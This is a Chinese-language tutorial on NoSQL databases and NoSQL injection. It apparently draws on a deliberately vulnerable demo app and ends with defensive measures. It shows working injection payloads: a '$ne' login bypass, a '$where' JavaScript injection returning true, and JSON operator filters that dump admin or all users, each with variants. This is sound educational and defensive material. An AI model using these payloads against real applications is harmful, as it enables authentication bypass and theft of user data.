# **什么是 NoSQL 数据库和 NoSQL 注入？**

## · NoSQL数据库

> 泛指非关系型数据库。它们不使用传统的 SQL 语言，数据结构灵活（如文档、键值、图、列存储），非常适合现代 Web 应用、大数据和实时应用。

### 1. MongoDB

> 数据以`文档形式`存储，文档类似于编程语言中的对象（如JSON）。文档被组织在“集合”中（类似于SQL中的表，但结构更灵活）。

**存储格式**：`BSON (Binary JSON)`，一种二进制的JSON格式，支持更多数据类型。

```json
// 文档 1
{
  "_id": ObjectId("507f1f77bcf86cd799439011"), // MongoDB自动生成的唯一主键
  "name": "Alice",
  "age": 30,
  "hobbies": ["reading", "hiking"],
  "address": {
    "street": "123 Main St",
    "city": "Springfield"
  }
}

// 文档 2 - 结构可以与文档1不同
{
  "_id": ObjectId("507f1f77bcf86cd799439012"),
  "username": "bob_1984",
  "email": "bob@example.com",
  "profile": {
    "job": "Engineer"
  }
  // 没有 age 和 address 字段
}
```

`特点：自然、灵活，嵌套结构能很好地表示一对多关系。`

### 2. CouchDB

> 与MongoDB类似，也是文档型数据库，但其设计哲学更偏向于Web。它使用HTTP API作为主要接口，并特别强调多版本并发控制。

**存储格式**：`JSON`

```json
{
  "_id": "user.alice", // 用户可以指定有意义的ID
  "_rev": "1-abc123...", // CouchDB特有的版本修订号，用于冲突解决
  "name": "Alice",
  "age": 30,
  "hobbies": ["reading", "hiking"]
}
```

`特点：每个文档都有 (_id) 和 (_rev)（修订版本）。视图（Views）通过JavaScript函数来定义查询，非常适合报告生成。`

### 3. Redis

> 数据存储在内存中，通过唯一的“键”来访问。它的强大之处在于“值”可以是多种复杂的数据结构。

**存储格式**：键与各种数据结构类型的值相关联。

```bash
# 字符串
SET user:1000:name "Alice"

# 哈希 - 适合存储对象
HSET user:1000 age 30 job "Engineer"

# 列表
LPUSH user:1000:hobbies "reading"
LPUSH user:1000:hobbies "hiking"

# 集合 - 无序且唯一
SADD user:1000:friends "Bob"
SADD user:1000:friends "Charlie"

# 有序集合
ZADD leaderboard 100 "Alice"
ZADD leaderboard 90 "Bob"
```

`特点：极快的读写速度，丰富的数据结构解决特定问题非常高效（如排行榜、消息队列等）。`

### 4. Cassandra

> 数据按行和列存储，但它更像一个“四维哈希表”。它的模式（Schema）是灵活的，每行可以有不同的列。

**存储格式**：数据存储在由`行键`、`列键`和`值`组成的结构中。

> 假设有一个 `users` 表，主键是 `user_id`。

| user_id | name  | email             | address_city | address_street |                          |
| :------ | :---- | :---------------- | :----------- | :------------- | ------------------------ |
| 1000    | Alice | alice@example.com | Springfield  | 123 Main St    |                          |
| 1001    | Bob   | bob@example.com   | NULL         | NULL           | // Bob这一行没有地址信息 |

> 在Cassandra的查询语言CQL中，它看起来像SQL：

```sql
CREATE TABLE users (
    user_id int PRIMARY KEY,
    name text,
    email text,
    address_city text,
    address_street text
);
INSERT INTO users (user_id, name, email, address_city, address_street)
VALUES (1000, 'Alice', 'alice@example.com', 'Springfield', '123 Main St');
```

> 实际上，数据是这样存储的：

```bash
Row Key: 1000
=> (name:"Alice", email:"alice@example.com", address_city:"Springfield", address_street:"123 Main St")

Row Key: 1001
=> (name:"Bob", email:"bob@example.com") // 这一行只有两列数据
```

`特点：为写入和大规模分布式读取而优化，具有极高的可扩展性和容错性。`

### 5. Neo4j

> 数据以“图”的形式存储，包含`节点`、`关系`和`属性`

**存储格式**：

- **节点**：代表实体（如人、地点、事物）。可以有标签（如 `Person`）和属性（键值对）。
- **关系**：连接两个节点的有向边。必须有类型（如 `KNOWS`, `LIVES_IN`）也可以有属性。
- **属性**：节点和关系上的键值对。

> 创建一个“Alice认识Bob”的关系图：

```cypher
// 创建节点
CREATE (alice:Person {name: 'Alice', age: 30}),
       (bob:Person {name: 'Bob', age: 25}),
       (ny:City {name: 'New York'})
// 创建关系
CREATE (alice)-[r:KNOWS {since: 2020}]->(bob)
CREATE (alice)-[:LIVES_IN]->(ny)
```

`特点：专门为处理高度互联的关系数据而设计，查询这类数据（如社交网络、推荐引擎、欺诈检测）的性能远超其他数据库。`

---

## · NoSQL 注入

> 与SQL注入类似，NoSQL注入也是一种攻击技术，它利用应用程序对用户输入验证不严的漏洞，向 NoSQL 数据库注入恶意的查询代码或操作符，从而执行未授权的数据库操作。

`SQL注入主要攻击SQL语法`

`NoSQL注入攻击的是NoSQL数据库的特定API、查询语言或数据结构（如JSON，BSON）。`

---

## · NoSQL注入的产生原因

> 根本原因与SQL注入一致：**将用户输入直接拼接或未经充分验证就融入到数据库查询中。**

在 NoSQL 环境中，这通常发生在：

- 应用程序将客户端（如 HTTP 请求体、URL 参数）提交的 JSON 或数组数据**直接**传递给数据库驱动或 ORM/ODM。
- 使用了允许执行任意 JavaScript 代码的数据库操作（如 MongoDB 的 `$where` 子句）。

---

# **漏洞演示**

## · 操作符注入绕过登录

> 在"不安全的登录"表单中：

### 1. 攻击载荷

```bash
用户名：admin
密码：{"$ne": "wrong"}
```

### 2. 原理解析

`正常查询流程：`

```javascript
// 正常用户输入
username = "admin"
password = "admin123"

// 生成的 MongoDB 查询
db.users.findOne({
  username: "admin",
  password: "admin123"
})
```

> 这个查询会精确匹配用户名和密码。

`攻击时的查询流程：`

```javascript
// 攻击者输入
username = "admin"
password = {"$ne": "wrong"}  // 这是一个对象，不是字符串！

// 生成的 MongoDB 查询
db.users.findOne({
  username: "admin",
  password: {"$ne": "wrong"}
})
```

`查询语义分析`

```bash
$ne 是 MongoDB 的"不等于"操作符
这个查询的意思是："查找用户名为 'admin' 且密码不等于 'wrong' 的文档"
由于数据库中 admin 用户的密码是 "admin123"（不等于 "wrong"），所以查询返回该用户
攻击成功：绕过密码验证
```

`为什么这会工作`

```bash
应用程序没有对输入进行类型检查
当 JSON 解析器遇到 {"$ne": "wrong"} 时，它将其解析为 JavaScript 对象
MongoDB 驱动接收到对象后，将其识别为查询操作符而不是普通值
```

`其他类似的攻击变种`

```javascript
// 返回密码存在的任何用户
{"$exists": true}
// 返回密码不为空的用户  
{"$ne": ""}
// 返回密码为字符串类型的用户
{"$type": "string"}
```

## ·  JavaScript 注入

> 在"JavaScript 注入"表单中：

### 1. 攻击载荷

```bash
搜索：admin"; return true; //
```

### 2. 原理解析

`正常查询流程`

```javascript
// 正常用户输入
search = "admin"

// 生成的 MongoDB 查询
db.users.find({
  $where: "this.username === 'admin'"
})
```

`攻击时的查询流程`

```javascript
// 攻击者输入
search = 'admin"; return true; //'

// 生成的 MongoDB 查询
db.users.find({
  $where: "this.username === 'admin'"; return true; //'"
})
```

`代码注入分析`

- `admin"` - 闭合原来的字符串
- `;` - 结束当前语句
- `return true;` - 注入的恶意代码，使整个 $where 函数返回 true
- `//` - JavaScript 注释，忽略掉后面的所有代码（包括原查询中剩余的单引号）

`最终执行的 JavaScript`

```javascript
function() {
  this.username === 'admin';  // 原查询条件
  return true;                // 注入的代码，强制返回 true
  //'                         // 注释掉的剩余代码
}
```

`攻击效果`

- `$where` 子句对集合中的每个文档执行这个函数
- 由于函数总是返回 `true`，**所有文档都满足条件**
- **攻击成功：返回数据库中的所有用户**

`其他攻击变种`

```javascript
// 返回所有用户
admin"; return true; //

// 基于条件提取数据  
admin"; return this.role === 'admin'; //

// 执行更复杂的逻辑
admin"; return this.password.length > 0; //
```

## · 操作符注入提取数据

> 在"操作符注入"表单中：

### 1. 攻击载荷

```bash
输入：{"role": "admin"}
```

### 2. 原理解析

`应用程序的处理逻辑`

```javascript
// 应用程序代码
let query = {};
if (filter) {
  query = JSON.parse(filter);  // 直接解析用户输入的 JSON
}
const users = await User.find(query);
```

`攻击载荷分析`

```json
{"role": "admin"}
```

> 这个 JSON 被解析后直接成为查询条件。

`生成的 MongoDB 查询`

```javascript
db.users.find({"role": "admin"})
```

`攻击效果`

- 查询返回所有角色为 "admin" 的用户
- **攻击成功：提取特权用户信息**

`更复杂的攻击变种`

```json
{
  "username": {"$ne": "nonexistent"},
  "role": "admin"
}
```

> 这会产生查询：`db.users.find({username: {$ne: "nonexistent"}, role: "admin"})`
>
> - 返回所有用户名不为 "nonexistent" 的管理员用户
> - 实际上是返回所有管理员用户

```json
{
  "$or": [
    {"role": "admin"},
    {"email": {"$regex": ".*"}}
  ]
}
```

> 这会产生查询：`db.users.find({$or: [{role: "admin"}, {email: {$regex: ".*"}}]})`
>
> - 返回所有管理员用户或邮箱匹配任何字符的用户
> - 实际上是返回所有用户

---

# **NoSQL 注入防御方案**

## · 输入验证与类型检查

```javascript
// 危险：直接使用用户输入
User.findOne({username: req.body.username, password: req.body.password});

// 安全：严格的输入验证
if (typeof username !== 'string' || typeof password !== 'string') {
    return res.status(403).send('Invalid input type');
}
if (!/^[a-zA-Z0-9]+$/.test(username)) {
    return res.status(403).send('Invalid username format');
}
```

## · 使用参数化查询/ORM

```javascript
// 使用 Mongoose 等 ODM（自动类型转换）
const user = await User.findOne({ username: req.body.username });
// 即使输入 {"$ne": "wrong"}，Mongoose 会将其转为字符串 "[object Object]"

// 安全的密码比较（在代码层面）
if (user && await bcrypt.compare(password, user.passwordHash)) {
    // 登录成功
}
```

## · 操作符过滤与清理

```javascript
// 使用 mongo-sanitize 等库
const sanitize = require('mongo-sanitize');
const cleanInput = sanitize(userInput); // 移除 $ 和 . 操作符

// 自定义操作符白名单
const allowedOperators = ['$and', '$or', '$eq'];
function sanitizeQuery(query) {
    Object.keys(query).forEach(key => {
        if (key.startsWith('$') && !allowedOperators.includes(key)) {
            delete query[key];
        }
    });
    return query;
}
```

## · 禁用危险特性

```javascript
// MongoDB 配置中禁用服务器端 JavaScript
mongod --noscripting

// 应用程序中避免使用危险操作
//  避免使用 $where
User.find({ $where: `this.name === '${userInput}'` });

//  使用安全的查询方法
User.find({ name: userInput });
```

## · 实施最小权限原则

```sql
-- 数据库用户只拥有必要权限
CREATE USER 'app_user'@'localhost' IDENTIFIED BY 'password';
GRANT SELECT, INSERT ON app_db.users TO 'app_user'@'localhost';
-- 不要授予 admin 或 root 权限
```

## · 使用对象关系映射(ORM)模式验证

```javascript
// Mongoose 模式定义
const userSchema = new mongoose.Schema({
    username: {
        type: String,
        required: true,
        match: /^[a-zA-Z0-9]+$/  // 输入验证
    },
    password: {
        type: String,
        required: true
    }
});

// 查询时会自动进行类型转换和验证
User.findOne({ username: req.body.username }); // 安全
```

## · 实施内容安全策略

```javascript
// 对 JSON 输入进行严格解析
app.use(express.json({
    strict: true,    // 只接受数组和对象
    limit: '10kb'    // 限制请求体大小
}));
```

## · 分层防御策略

```bash
用户输入 → 输入验证 → 业务逻辑处理 → 查询构建 → 数据库执行
     ↓          ↓           ↓           ↓          ↓
   WAF过滤   类型检查    数据清洗    参数化查询   最小权限
```

> **永远不信任用户输入** - 所有输入都是恶意的，直到被验证
>
> **白名单优于黑名单** - 只允许已知安全的模式
>
> **最小权限原则** - 数据库用户只拥有必要权限
>
> **深度防御** - 多层安全措施，避免单点失效
>
> **安全默认配置** - 默认拒绝，明确允许

